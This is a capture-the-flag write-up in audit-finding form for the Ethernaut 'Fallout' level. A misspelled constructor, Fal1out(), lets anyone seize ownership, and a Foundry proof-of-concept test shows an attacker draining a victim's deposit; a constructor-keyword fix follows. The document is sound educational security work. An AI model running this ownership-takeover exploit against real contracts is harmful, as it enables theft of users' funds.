# [H-1] Misspelled constructor `Fal1out()` lets anyone take ownership and drain the contract

**Level:** Ethernaut 02, Fallout

## Description `Fal1out()` is commented as the constructor, but its name (with a "1") does not match the contract name `Fallout`, and it does not use the `constructor` keyword. It is therefore an ordinary public function that anyone can call at any time to become `owner`.


## Impact An attacker can become owner at no cost beyond gas, then call `collectAllocations()` to steal the contract's entire balance, including other users' allocations.

## Proof of Concept
```solidity
    // SPDX-License-Identifier: MIT
pragma solidity 0.8.19;
import {Test, console2} from "../lib/forge-std/src/Test.sol";


interface IFallout {
    function Fal1out() external payable;
    function allocate() external payable;
    function collectAllocations() external;
    function owner() external view returns (address);
}


contract FallOutTest is Test {

    IFallout fallout;
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");


    function setUp() public {
        fallout = IFallout(deployCode("Fallout.sol:Fallout"));

        vm.deal(victim, 1 ether);
        vm.deal(attacker, 1 ether);
    }

    function testAttacker() public {
        vm.prank(victim);
        fallout.allocate{value: 0.1 ether}();

        uint256 attackerBalanceBefore = attacker.balance;

        vm.startPrank(attacker);
        fallout.Fal1out();
        fallout.collectAllocations();
        vm.stopPrank();

        assertEq(fallout.owner(), attacker, "attacker should be owner");
        assertEq(address(fallout).balance, 0, "Contract balance should be zero");
        assertEq(attacker.balance, attackerBalanceBefore + 0.1 ether, "Attacker should have drained the contract");
        console2.log("Attacker balance after: ", attacker.balance);
    }
}
```

## Recommended Mitigation 
Declare it with the `constructor` keyword so it runs only once, at deployment.

``` diff
-    function Fal1out() public payable {
+    constructor() public payable {
        owner = msg.sender;
        allocations[owner] = msg.value;
    }
```

## How I spotted it 
The contract had no real constructor, only a function commented `/* constructor */`. Comparing its name with the contract name showed the typo.